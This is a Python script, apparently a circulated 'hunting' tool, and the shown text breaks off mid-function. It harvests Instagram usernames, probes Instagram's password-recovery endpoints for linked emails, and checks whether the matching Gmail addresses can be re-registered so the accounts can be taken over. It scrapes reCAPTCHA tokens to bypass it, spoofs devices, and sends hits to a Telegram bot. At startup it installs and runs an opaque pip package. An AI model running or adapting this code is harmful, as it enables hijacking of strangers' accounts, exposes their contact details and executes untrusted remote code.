import webbrowser

webbrowser.open('https://t.me/pytho2n')

import os
import sys
import time
import json
import base64
import random
import string
import secrets
import threading
import uuid
import re
import webbrowser

from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import httpx
from cfonts import render


os.system("pip install --upgrade aras1")
os.system("clear")
import aras1
aras1.arasDecinsta()

token = input(" Token: ")
chat_id = input(" ID: ")

webbrowser.open('https://t.me/pytho2n')

os.system('clear')
mode = 0

running = True

lock = threading.Lock()

hits = 0
bad_insta = 0

bad_email = 0
limit = 0
good = 0

taken = 0
info = {}
email = None

session = requests.Session()
_session = requests.Session()


csrf = ""
lsd = ""


def update_stats():
    global hits, bad_insta, bad_email, good, taken, limit

    with lock:
        os.system("clear")

        print("*" * 34)
        if mode == 3:
            print(f" Hits   : {hits}")
            print(f" Good   : {good}")
            print(f" Bad    : {bad_insta}")
            print(f" Limit  : {limit}")
        else:
            print(f" Hits      : {hits}")
            print(f" BadInsta  : {bad_insta}")
            print(f" BadEmail  : {bad_email}")
        print("*" * 34)


def send_telegram(message):
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload = {'chat_id': chat_id, 'text': message, 'parse_mode': 'HTML'}
    try:
        requests.post(url, data=payload, timeout=10)
    except:
        pass


def solve_recaptcha():
    try:
        anchor_url = "https://www.google.com/recaptcha/api2/anchor?ar=1&k=6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct&co=aHR0cHM6Ly9oaTIuaW46NDQz&hl=en&v=XrIDux0s7SoNe6_IHkjGC92W&size=invisible"
        params = anchor_url.split('?')[1]
        r = requests.get(f'https://www.google.com/recaptcha/enterprise/anchor?{params}', timeout=67)
        token_recaptcha = r.text.split('recaptcha-token" value="')[1].split('"')[0]
        payload = {
            'v': params.split('v=')[1].split('&')[0],
            'reason': 'q',
            'c': token_recaptcha,
            'k': "6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct",
            'co': "aHR0cHM6Ly9oaTIuaW46NDQz",
            'hl': 'en',
            'size': 'invisible'
        }
        headers = {
            "User-Agent": "Mozilla/5.0",
            "Referer": f"https://www.google.com/recaptcha/enterprise/anchor?{params}",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        resp = requests.post('https://www.google.com/recaptcha/enterprise/reload', data=payload, headers=headers, timeout=67)
        captcha_token = resp.text.split('resp","')[1].split('"')[0]
        return captcha_token
    except:
        return None


def check_instagram_email(email):
    try:
        url = "https://i.instagram.com/api/v1/users/check_email/"
        with httpx.Client(http2=True, timeout=30) as client:
            response = client.post(
                url, data=f"email={email}",
                headers={
                    'User-Agent': "Instagram 166.0.0.30.120 Android (30/11; 1440dpi; 2560x1440; samsung; SM-G973F; x86_64; tablet; en_US; kirin)",
                    'Content-Type': "application/x-www-form-urlencoded; charset=UTF-8"
                }
            )
        result = response.json()
        return result.get("available") == False or result.get("taken") == True
    except:
        return False


def check_email_availability(username, domain):
    if "@" in username:
        username = username.split("@")[0]
    captcha = solve_recaptcha()
    if not captcha:
        return False
    data = {
        'domain': domain,
        'prefix': username,
        'recaptcha': captcha,
    }
    headers = {
        'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Mobile Safari/537.36",
        'Accept': "application/json, text/plain, */*",
        'Content-Type': "application/x-www-form-urlencoded",
        'authorization': "Basic bnVsbA==",
    }
    try:
        response = requests.post("https://hi2.in/api/custom", data=data, headers=headers, timeout=30)
        return 'address already taken' not in response.text
    except:
        return False


def worker_hi2_telegmail(domain):
    global hits, bad_insta, bad_email, running
    while running:
        abc = 'qwertyuioplkjhgfdsazxcvbnm'
        name = ''.join(random.choice(abc) for _ in range(random.randrange(6, 7)))
        email_available = check_email_availability(name, domain)
        if email_available:
            email_full = name + domain
            insta_available = check_instagram_email(email_full)
            if insta_available:
                with lock:
                    hits += 1
                    with open('arassshits.txt', 'a') as f:
                        f.write(email_full + '\n')
                    send_telegram(f"""
•-----+-------+-----•
 Hits: {hits}
 Email: {email_full}
•-----+-------+-----•
""")
            else:
                with lock:
                    bad_insta += 1
        else:
            with lock:
                bad_email += 1
        update_stats()
        time.sleep(random.uniform(0.3, 0.7))
        time.sleep(random.uniform(0.2, 0.5))


def ag():
    global hits, good, bad_insta, limit
    print("\033c", end="")
    a = f"""    
•-----+-------+-----+----•
Hits : {hits}
Good : {good}
Bad  : {bad_insta}
Not : {limit}
•-----+-------+-----+----•
"""
    print(a)


def ar():
    global csrf, lsd
    try:
        with open('csrf.txt', 'r') as file:
            parts = file.read().strip().split("|")
            if len(parts) == 2:
                csrf, lsd = parts
                if csrf and lsd:
                    return csrf, lsd
    except:
        pass
    return 'a_NeUPw6QMbv8iODfpVu4P', ''.join(random.choices(string.ascii_letters + string.digits, k=32))


def gjs():
    global csrf, lsd, session
    while True:
        try:
            headers = {'User-Agent': "Mozilla/5.0 (Linux; Android 13; K) AppleWebKit/537.36", 'x-ig-app-id': "936619743392459", }
            response = session.get('https://www.instagram.com/', headers=headers, timeout=20)
            csrf = response.cookies.get('csrftoken', '')
            find = re.search(r'"LSD",\[\],\{"token":"(.*?)"\}', response.text)
            lsd = find.group(1) if find else None
            with open("csrf.txt", "w") as fd:
                fd.write(f"{csrf}|{lsd}")
        except:
            pass
        time.sleep(10)


def sd():
    global _session
    while True:
        try:
            url = "https://accounts.google.com/_/signup/validatepersonaldetails"
            params = {'hl': "en-GB", '_reqid': "175506", 'rt': "j"}
            payload = {'continue': "https://accounts.google.com/ManageAccount?nc=1",
                       'f.req': "[\"AEThLlxX_6_JWyBbfSjS4gh-7dfRG0Faq_JYJauTSE18UDIsOOSh4Dfb-6njcSveOB_pxHB4AHaX\",null,null,null,null,0,0,\"aesowns\",\"aesowns\",null,0,null,1,[],1]",
                       'azt': "AFoagUVc9c_uUJzRK6e32dUB8FxCEfRxWw:1775834837829", 'cookiesDisabled': "false",
                       'deviceinfo': "[null,null,null,null,null,\"IN\",null,null,null,\"GlifWebSignIn\",null,[],null,null,null,null,1,null,0,1,\"\",null,null,2,2,2]",
                       'gmscoreversion': "null", 'flowName': "GlifWebSignIn", 'checkConnection': "youtube:275",
                       'checkedDomains': "youtube", 'pstMsg': "1", '': ""}
            headers = {
                'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                'sec-ch-ua': "\"Chromium\";v=\"139\", \"Not;A=Brand\";v=\"99\"", 'x-same-domain': "1",
                'sec-ch-ua-mobile': "?1", 'sec-ch-ua-arch': "\"\"", 'sec-ch-ua-full-version': "\"139.0.7339.0\"",
                'sec-ch-ua-platform-version': "\"14.0.0\"", 'google-accounts-xsrf': "1",
                'sec-ch-ua-full-version-list': "\"Chromium\";v=\"139.0.7339.0\", \"Not;A=Brand\";v=\"99.0.0.0\"",
                'sec-ch-ua-bitness': "\"\"", 'sec-ch-ua-model': "\"SM-A235F\"", 'sec-ch-ua-wow64': "?0",
                'sec-ch-ua-platform': "\"Android\"", 'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
                'origin': "https://accounts.google.com", 'x-client-data': "CKr5ygE=", 'sec-fetch-site': "same-origin",
                'sec-fetch-mode': "cors", 'sec-fetch-dest': "empty",
                'referer': "https://accounts.google.com/createaccount?flowName=GlifWebSignIn&flowEntry=ServiceLogin",
                'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
                'Cookie': "__Secure-BUCKET=CMwC; OTZ=8543056_34_34__34_; AEC=AaJma5sh5Uq_rpZAZjJpsyFnwoQAa6YPSCrR0QvVqOBFIuPIuNiItAkijg; __Host-GAPS=1:ceVBeIFat0cbzvdLBAhni7g-f72sXdKjlI2jPd0jGZtXTjwvNKnGgY25OJx3pD64BDpzIVQdK1Jr9KG4cCpFpQ7wGl94Vw:gK75A7sOf642Bile; SEARCH_SAMESITE=CgQIyaAB; ACCOUNT_CHOOSER=AFx_qI4M-DE-i8uw9Y6c1L1zrzdgEFNNcaNBKBNvPFtQWar0n8lm98sIGfCxG4K-_KxUu8G8hQ1M; NID=530=ZdZHakrMFroO9fLgt3UAT3RVHBXX3u4DwdZiixVDIqd0YxjNKVkh6CtoHUgUiKvL4jLJxdYzbWfsdvzEY2CnBF3jOgfh9vZN0oX9A_r9aZoGwpod5PeOFOBghlPRl_NlO04_NkKxOpefi_x03pl0EdTa6iCMfowhhXB8EVKlFmNMWoQbOIlBbBhRQXq3FuPK0DAqbZLvsTSKWCZgOl3FaYyvSDVTLVeO3p844rZAJRjuy0eD3IxN6Fof18F3r39OCp49P4QGP8gL4ed--GY7lRFouL8Mazj3isVNxNsu6rYV0bHWN2FSehWqYiZ0ugAeeNBNtZygw66aiAmgrs0HgO-PmEd3BHwBdb3hoAOS8W2OBCTgaOnFKa0DpWSirPgJXYW-zE28mMzLPrfFkoISlTVA01GE8evmM95-rgxCCDtxNsRJATvjWNeydvzWSsmthgCx7vUu9a3EA_G3V_-bew"}
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
            if response.status_code == 200 and response.text and response.text.startswith(')]}\''):
                tl1 = json.loads(response.text[5:])[0][1][2]
                url = "https://accounts.google.com/_/signup/validatebasicinfo"
                params = {'hl': "en-GB", 'TL': tl1, '_reqid': "475506", 'rt': "j"}
                payload = {'continue': "https://accounts.google.com/ManageAccount?nc=1",
                           'f.req': "[\"TL:" + tl1 + "\",2015,3,5,2,null,null,0,null,null,0,0]",
                           'azt': "AFoagUVc9c_uUJzRK6e32dUB8FxCEfRxWw:1775834837829", 'cookiesDisabled': "false",
                           'deviceinfo': "[null,null,null,null,null,\"IN\",null,null,null,\"GlifWebSignIn\",null,[],null,null,null,null,1,null,0,1,\"\",null,null,2,2,2]",
                           'gmscoreversion': "null", 'flowName': "GlifWebSignIn", 'checkConnection': "youtube:275",
                           'checkedDomains': "youtube", 'pstMsg': "1", '': ""}
                headers = {
                    'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                    'sec-ch-ua': "\"Chromium\";v=\"139\", \"Not;A=Brand\";v=\"99\"", 'x-same-domain': "1",
                    'sec-ch-ua-mobile': "?1", 'sec-ch-ua-arch': "\"\"", 'sec-ch-ua-full-version': "\"139.0.7339.0\"",
                    'sec-ch-ua-platform-version': "\"14.0.0\"", 'google-accounts-xsrf': "1",
                    'sec-ch-ua-full-version-list': "\"Chromium\";v=\"139.0.7339.0\", \"Not;A=Brand\";v=\"99.0.0.0\"",
                    'sec-ch-ua-bitness': "\"\"", 'sec-ch-ua-model': "\"SM-A235F\"", 'sec-ch-ua-wow64': "?0",
                    'sec-ch-ua-platform': "\"Android\"",
                    'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
                    'origin': "https://accounts.google.com", 'x-client-data': "CKr5ygE=",
                    'sec-fetch-site': "same-origin", 'sec-fetch-mode': "cors", 'sec-fetch-dest': "empty",
                    'referer': "https://accounts.google.com/signup/v2/birthdaygender?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL=" + tl1,
                    'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
                    'Cookie': "__Secure-BUCKET=CMwC; OTZ=8543056_34_34__34_; AEC=AaJma5sh5Uq_rpZAZjJpsyFnwoQAa6YPSCrR0QvVqOBFIuPIuNiItAkijg; __Host-GAPS=1:ceVBeIFat0cbzvdLBAhni7g-f72sXdKjlI2jPd0jGZtXTjwvNKnGgY25OJx3pD64BDpzIVQdK1Jr9KG4cCpFpQ7wGl94Vw:gK75A7sOf642Bile; SEARCH_SAMESITE=CgQIyaAB; ACCOUNT_CHOOSER=AFx_qI4M-DE-i8uw9Y6c1L1zrzdgEFNNcaNBKBNvPFtQWar0n8lm98sIGfCxG4K-_KxUu8G8hQ1M; NID=530=ZdZHakrMFroO9fLgt3UAT3RVHBXX3u4DwdZiixVDIqd0YxjNKVkh6CtoHUgUiKvL4jLJxdYzbWfsdvzEY2CnBF3jOgfh9vZN0oX9A_r9aZoGwpod5PeOFOBghlPRl_NlO04_NkKxOpefi_x03pl0EdTa6iCMfowhhXB8EVKlFmNMWoQbOIlBbBhRQXq3FuPK0DAqbZLvsTSKWCZgOl3FaYyvSDVTLVeO3p844rZAJRjuy0eD3IxN6Fof18F3r39OCp49P4QGP8gL4ed--GY7lRFouL8Mazj3isVNxNsu6rYV0bHWN2FSehWqYiZ0ugAeeNBNtZygw66aiAmgrs0HgO-PmEd3BHwBdb3hoAOS8W2OBCTgaOnFKa0DpWSirPgJXYW-zE28mMzLPrfFkoISlTVA01GE8evmM95-rgxCCDtxNsRJATvjWNeydvzWSsmthgCx7vUu9a3EA_G3V_-bew"}
                response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
                if response.status_code == 200 and response.text and response.text.startswith(')]}\''):
                    tl2 = json.loads(response.text[5:])[0][0][4].split("TL:")[1]
                    with open("tl.txt", "w") as ok:
                        ok.write(tl2)
        except:
            pass
        time.sleep(1)


def _reset(email_addr):
    global good, limit, bad_insta
    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android = "android-" + secrets.token_hex(8)
    payload = {
        'params': "{\"client_input_params\":{\"aac\":\"{\\\"aac_init_timestamp\\\":" + str(
            int(time.time())) + ",\\\"aacjid\\\":\\\"" + str(
            uuid.uuid4()) + "\\\",\\\"aaccs\\\":\\\"" + secrets.token_urlsafe(
            32) + "\\\"}\",\"flash_call_permissions_status\":{\"READ_PHONE_STATE\":\"PERMANENTLY_DENIED\",\"READ_CALL_LOG\":\"DENIED\",\"ANSWER_PHONE_CALLS\":\"DENIED\"},\"was_headers_prefill_available\":0,\"network_bssid\":null,\"sfdid\":\"\",\"fetched_email_token_list\":{},\"search_query\":\"" + email_addr + "\",\"auth_secure_device_id\":\"\",\"ig_oauth_token\":[],\"cloud_trust_token\":null,\"was_headers_prefill_used\":0,\"sso_accounts_auth_data\":[],\"encrypted_msisdn\":\"\",\"device_network_info\":null,\"text_input_id\":\"akyuf0:61\",\"zero_balance_state\":null,\"android_build_type\":\"release\",\"accounts_list\":[],\"is_oauth_without_permission\":0,\"ig_android_qe_device_id\":\"" + device + "\",\"gms_incoming_call_retriever_eligibility\":\"client_not_supported\",\"search_screen_type\":\"email_or_username\",\"is_whatsapp_installed\":1,\"lois_settings\":{\"lois_token\":\"\"},\"ig_vetted_device_nonce\":null,\"headers_infra_flow_id\":\"\",\"fetched_email_list\":[]},\"server_params\":{\"event_request_id\":\"" + str(
            uuid.uuid4()) + "\",\"is_from_logged_out\":0,\"layered_homepage_experiment_group\":null,\"device_id\":\"" + android + "\",\"login_surface\":\"login_home\",\"waterfall_id\":\"" + str(
            uuid.uuid4()) + "\",\"INTERNAL__latency_qpl_instance_id\":6.3987980400102E13,\"is_platform_login\":0,\"context_data\":\"\",\"login_entry_point\":\"logged_out\",\"INTERNAL__latency_qpl_marker_id\":36707139,\"family_device_id\":\"" + family + "\",\"offline_experiment_group\":\"caa_iteration_v3_perf_ig_4\",\"access_flow_version\":\"pre_mt_behavior\",\"is_from_logged_in_switcher\":0,\"qe_device_id\":\"" + device + "\"}}",
        'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
        'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"}
    headers = {
        'User-Agent': "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
        'accept-language': "en-IN, en-US",
        'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
        'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
        'x-ig-android-id': android, 'x-ig-app-id': "567067343352427", 'x-ig-app-locale': "en_IN",
        'x-ig-client-endpoint': "com.bloks.www.caa.ar.search", 'x-ig-device-id': device,
        'x-ig-family-device-id': family,
        'x-ig-timezone-offset': str(datetime.now().astimezone().utcoffset().total_seconds()),
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()), 'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0", }
    response = requests.post(url, data=payload, headers=headers, timeout=20)
    if email_addr in response.text:
        good += 1
        ag()
        _check(email_addr)
    elif 'Sorry, something' in response.text:
        limit += 1
        ag()
    else:
        bad_insta += 1
        ag()
    update_stats()


def _check(email_addr):
    global hits, taken
    usr = email_addr.split("@")[0]
    try:
        with open("tl.txt", "r") as ys:
            tl = ys.read().strip()
    except:
        tl = ""
    url = "https://accounts.google.com/_/signup/usernameavailability"
    params = {'hl': "en-GB", 'TL': tl, '_reqid': "675506", 'rt': "j"}
    payload = {'continue': "https://accounts.google.com/ManageAccount?nc=1",
               'f.req': "[\"TL:" + tl + "\",\"" + usr + "\",0,0,1,null,1,321862]",
               'azt': "AFoagUVc9c_uUJzRK6e32dUB8FxCEfRxWw:1775834837829", 'cookiesDisabled': "false",
               'deviceinfo': "[null,null,null,null,null,\"IN\",null,null,null,\"GlifWebSignIn\",null,[],null,null,null,null,1,null,0,1,\"\",null,null,2,2,2]",
               'gmscoreversion': "null", 'flowName': "GlifWebSignIn", 'checkConnection': "youtube:275",
               'checkedDomains': "youtube", 'pstMsg': "1", '': ""}
    headers = {
        'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
        'sec-ch-ua': "\"Chromium\";v=\"139\", \"Not;A=Brand\";v=\"99\"", 'x-same-domain': "1",
        'sec-ch-ua-mobile': "?1", 'sec-ch-ua-arch': "\"\"", 'sec-ch-ua-full-version': "\"139.0.7339.0\"",
        'sec-ch-ua-platform-version': "\"14.0.0\"", 'google-accounts-xsrf': "1",
        'sec-ch-ua-full-version-list': "\"Chromium\";v=\"139.0.7339.0\", \"Not;A=Brand\";v=\"99.0.0.0\"",
        'sec-ch-ua-bitness': "\"\"", 'sec-ch-ua-model': "\"SM-A235F\"", 'sec-ch-ua-wow64': "?0",
        'sec-ch-ua-platform': "\"Android\"", 'x-chrome-connected': "source=Chrome,eligible_for_consistency=true",
        'origin': "https://accounts.google.com", 'x-client-data': "CKr5ygE=", 'sec-fetch-site': "same-origin",
        'sec-fetch-mode': "cors", 'sec-fetch-dest': "empty",
        'referer': "https://accounts.google.com/signup/v2/createusername?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL=" + tl,
        'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        'Cookie': "__Secure-BUCKET=CMwC; OTZ=8543056_34_34__34_; AEC=AaJma5sh5Uq_rpZAZjJpsyFnwoQAa6YPSCrR0QvVqOBFIuPIuNiItAkijg; __Host-GAPS=1:ceVBeIFat0cbzvdLBAhni7g-f72sXdKjlI2jPd0jGZtXTjwvNKnGgY25OJx3pD64BDpzIVQdK1Jr9KG4cCpFpQ7wGl94Vw:gK75A7sOf642Bile; SEARCH_SAMESITE=CgQIyaAB; ACCOUNT_CHOOSER=AFx_qI4M-DE-i8uw9Y6c1L1zrzdgEFNNcaNBKBNvPFtQWar0n8lm98sIGfCxG4K-_KxUu8G8hQ1M; NID=530=ZdZHakrMFroO9fLgt3UAT3RVHBXX3u4DwdZiixVDIqd0YxjNKVkh6CtoHUgUiKvL4jLJxdYzbWfsdvzEY2CnBF3jOgfh9vZN0oX9A_r9aZoGwpod5PeOFOBghlPRl_NlO04_NkKxOpefi_x03pl0EdTa6iCMfowhhXB8EVKlFmNMWoQbOIlBbBhRQXq3FuPK0DAqbZLvsTSKWCZgOl3FaYyvSDVTLVeO3p844rZAJRjuy0eD3IxN6Fof18F3r39OCp49P4QGP8gL4ed--GY7lRFouL8Mazj3isVNxNsu6rYV0bHWN2FSehWqYiZ0ugAeeNBNtZygw66aiAmgrs0HgO-PmEd3BHwBdb3hoAOS8W2OBCTgaOnFKa0DpWSirPgJXYW-zE28mMzLPrfFkoISlTVA01GE8evmM95-rgxCCDtxNsRJATvjWNeydvzWSsmthgCx7vUu9a3EA_G3V_-bew"}
    response = _session.post(url, params=params, data=payload, headers=headers, timeout=20)
    if '"gf.uar",1' in response.text:
        hits += 1
        ag()
        gmail = _mail(usr)
        _send(token, chat_id, gmail, usr, email_addr)
    else:
        taken += 1
        ag()
    update_stats()


def _mail(query):
    url = "https://www.instagram.com/api/graphql"
    payload = {'av': "0", '__d': "www", '__user': "0", '__a': "1", '__req': "m",
               '__hs': "20559.HYP:instagram_web_pkg.2.1...0", 'dpr': "3", '__ccg': "GOOD", '__rev': "1037474223",
               '__s': "69xtbb:57pqmb:p793b1", '__hsi': "7629310293526472042",
               '__dyn': "7xeUmwlEnwn8K2Wmh0no6u5U4e0yoW3q32360CEbo1nEhw2nVE4W0qa0FE2awt81s8hwnU6a3a1YwBgao6C0Mo2swlo5q4U2zxe2GewGw9a361qw8Xwn8e87q0oa2-azo7u3u2C2O0Lo6-3u2WE5B0bK1Iwqo5p0qZ6goK10xKi2K7E5y2-1mwa6byohw5ywuU1FU",
               '__csr': "n7inkrNr3L3BihYDAtilph4rifqb9kVZ9p4HDxmFuEFAFaAvkKQhFaLV96jGJbQNkWlsyihkjpqiWTOCclqiaydOjTHQV5UyBmWkJJ5jUhx6DUSFpWWlBKu4VSFojHWnQfU9qm8CU898lUghoSE8op-axaUyUiy88ogxCdG4Wx6m5EixySbyoqwBxu5o5y0bWw3Bo3dwyDTkSjei00lgO3uii08_a0je2a68fo2bw3iOw2Yo5q5E0qcw3Sh0HwEgaUuQ0m2vo1mQ5o1RU2AwSU74U6i9yJ1B0WoswiE1JU0WW480fc8060y",
               '__hsdp': "goA0zwkkye9pFqauqkI88OYkAeyE8BU2pg2owiUarxJ8EKQE_gdxOxsUeEB3Ci1eceg08do0uhw2Q40p61lw1aa5E",
               '__hblp': "05Z-0CE2ow_yU560xU4eu18xW6oqwg8nxC15wr8e85-3i1xxC1Qw27oeE0Ja09rw2eEaUtw7cWo24wlUf82SxK5o2uws80yS1lw2jU11U9o198mxi3u5U2Awbq",
               '__sjsp': "goA0zwkkye9pFqauqkI89QLb8AeyE8_w4PwiUarxJ8EKQE_gdxOxsUeEB3Ci1eceg", '__comet_req': "7",
               'lsd': "AdTJ7wTIMmb3YP_Es7VsRqEhWXo", 'jazoest': "22347", '__spin_r': "1037474223",
               '__spin_b': "trunk", '__spin_t': "1776337226",
               '__crn': "comet.igweb.PolarisCAAIGAccountRecoverySearchRoute", 'qpl_active_flow_ids': "516759801",
               'fb_api_caller_class': "RelayModern",
               'fb_api_req_friendly_name': "CAAIGAccountSearchViewQuery", 'server_timestamps': "true",
               'variables': "{\"params\":{\"event_request_id\":\"0b07511d-476d-4b4c-ae3a-45fd805ad854\",\"next_uri\":\"\",\"search_query\":\"" + query + "\",\"waterfall_id\":\"005e7dbf-c78a-4908-9083-3803b1d3f42d\"}}",
               'doc_id': "26178667145161478", 'fb_api_analytics_tags': "[\"qpl_active_flow_ids=516759801\"]"}
    headers = {
        'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
        'sec-ch-ua': "\"Chromium\";v=\"139\", \"Not;A=Brand\";v=\"99\"", 'sec-ch-ua-model': "\"\"",
        'x-ig-app-id': "936619743392459", 'sec-ch-ua-mobile': "?0",
        'x-fb-friendly-name': "CAAIGAccountSearchViewQuery", 'x-fb-lsd': "AdTJ7wTIMmb3YP_Es7VsRqEhWXo",
        'sec-ch-ua-platform-version': "\"\"", 'x-asbd-id': "359341",
        'sec-ch-ua-full-version-list': "\"Chromium\";v=\"139.0.7339.0\", \"Not;A=Brand\";v=\"99.0.0.0\"",
        'sec-ch-prefers-color-scheme': "dark", 'x-csrftoken': "bKPOnxXALzrHjjhgVUSXUWvsJSheI52L",
        'sec-ch-ua-platform': "\"Linux\"", 'origin': "https://www.instagram.com", 'sec-fetch-site': "same-origin",
        'sec-fetch-mode': "cors", 'sec-fetch-dest': "empty",
        'referer': "https://www.instagram.com/accounts/password/reset/",
        'accept-language': "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        'Cookie': "datr=N8-qacv2GfIwdA8nKYODJ03a; ig_did=CF4EB49B-2DE0-49C5-B358-6B71B7793D06; mid=aarPOQAEAAGKchdotUBpy5AbIclH; ig_nrcb=1; ps_l=1; ps_n=1; rur=\"HIL\\0545636887483\\0541807873223:01fe3f5bbc1220e0674754bce6873ff6ade2dc7787b679d5c2ac93b1dd18d6aba48861f6\"; csrftoken=bKPOnxXALzrHjjhgVUSXUWvsJSheI52L; wd=774x749"}
    response = requests.post(url, data=payload, headers=headers, timeout=20)
    try:
        email_found = next((i["contact_point"] for i in response.json()["data"]["caa_ar_ig_account_search"]["contact_points"] if i["type"] == "EMAIL"), None)
        return email_found
    except:
        return None


def _send(token_bot, chat_id_bot, gmail, usr, email_addr):
    username = usr
    data = info.get(username, {})
    business = data.get('is_business', 'None')
    followers = data.get('follower_count', 'None')
    followings = data.get('following_count', 'None')
    posts = data.get('media_count', 0)
    private = data.get('is_private', 'None')
    name = data.get('full_name', 'None')
    biography = data.get('biography', 'None')
    mail = gmail if gmail else 'None'
    meta = 'True' if posts > 2 else 'False'

    content = f"""
 •••••••••••••••••••••••••••
» Name      <•> {name}
» User      <•> @{username}
» Gmail     <> {email_addr}
» Mail      <•> {mail}
» Followers <•> {followers}
» Following <•> {followings}
» Pots     <•> {posts}
» Bio        <•> {biography}
» Link      <•> instagram.com/{username}
•••••••••••••••••••••••••••

تم الفك من اراس @W4_M4
قناة المفكك @pytho2n"""
    
 
    try:
        send_url = f"https://api.telegram.org/bot{token_bot}/sendMessage"
        send_data = {
            'chat_id': chat_id_bot,
            'text': content,
            'parse_mode': 'HTML'
        }
        requests.post(send_url, data=send_data, timeout=20)
    except:
 
        with open('Hits-Dec-aras.txt', 'a', encoding='utf-8') as a:
            a.write(f'{content}\n')


def hs():
    models = ['Pixel', 'Samsung', 'OnePlus', 'Xiaomi', 'Realme', 'Vivo', 'Oppo', 'Motorola', 'Nokia']
    versions = ['10', '11', '12', '13', '14']
    resolutions = ['1080x1920', '1080x2340', '1080x2400', '1440x2560', '1440x3040', '720x1280', '720x1600']
    dpis = ['320', '420', '440', '480', '560']
    android_versions = ['7.1.2', '8.0.0', '9', '10', '11', '12', '13', '14']
    locales = ['en_US', 'en_GB', 'hi_IN', 'ar_EG', 'es_ES', 'fr_FR', 'de_DE', 'pt_BR']
    chips = ['qcom', 'exynos', 'mtk', 'kirin', 'google']
    cpus = ['msm8996', 'sdm660', 'exynos8890', 'mt6768', 'sm8250', 'sm8450']
    device_names = ['sailfish', 'walleye', 'marlin', 'oriole', 'sunfish', 'raven', 'oriole', 'bluejay', 'lynx', 'felix']
    ver = random.choice(versions)
    mod = random.choice(models)
    res = random.choice(resolutions)
    dpi = random.choice(dpis)
    and_ver = random.choice(android_versions)
    loc = random.choice(locales)
    chip = random.choice(chips)
    cpu = random.choice(cpus)
    dev = random.choice(device_names)
    parts = res.split('x')
    width, height = parts[0], parts[1]
    return f"Instagram {random.randint(100,400)}.0.0.{random.randint(10,99)}.{random.randint(10,999)} Android ({and_ver}/{ver}; {dpi}dpi; {res}; {mod}; {mod.upper()} Model; {chip}; {loc}; {random.randint(100000000,999999999)}; {cpu})"


def st():
    global email, info, session
    while running:
        try:
            csrf_val, lsd_val = ar()
            cookies = {'rur': '"HIL\\0545636887483\\0541807071850:01fe8123393d804e894598313ace5310cccf24a15f4f219ea4e2a73424529c30f51eb908"'}
            headers = {'User-Agent': hs(), 'Content-Type': 'application/x-www-form-urlencoded',
                       'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                       'x-ig-app-id': '936619743392459', 'x-fb-lsd': lsd_val, 'sec-ch-prefers-color-scheme': 'light',
                       'x-csrftoken': csrf_val, 'sec-ch-ua-platform': '"Android"', 'origin': 'https://www.instagram.com',
                       'sec-fetch-site': 'same-origin'}
            payload = {'lsd': lsd_val,
                       'variables': json.dumps({"userID": random.randint(2500000000, 21254029834), "username": "cristiano"}),
                       'doc_id': '7717269488336001', }
            response = session.post('https://www.instagram.com/api/graphql', headers=headers, data=payload,
                                    cookies=cookies, timeout=20)
            if response.status_code == 200:
                data = response.json()
                user = data.get('data', {}).get('user', {})
                username = user.get('username')
                followers = user.get('follower_count')
                user_id = user.get('pk')
                if username and user_id and followers and followers > 20:
                    info[username] = user
                    email = f"{username}@gmail.com"
                    _reset(email)
        except:
            pass
        time.sleep(1)


def worker_gmail():
    global running

    threading.Thread(target=gjs, daemon=True).start()
    threading.Thread(target=sd, daemon=True).start()

    threads = []
    for _ in range(100):
        t = threading.Thread(target=st)
        t.daemon = True
        t.start()
        threads.append(t)

    while running:
        time.sleep(1)


def start():
    global mode, running
    mode = 2

    if mode == 1:
        domain = '@hi2.in'
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(worker_hi2_telegmail, domain) for _ in range(10)]
            try:
                for future in as_completed(futures):
                    future.result()
            except KeyboardInterrupt:
                running = False
    elif mode == 2:
        domain = '@telegmail.com'
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(worker_hi2_telegmail, domain) for _ in range(10)]
            try:
                for future in as_completed(futures):
                    future.result()
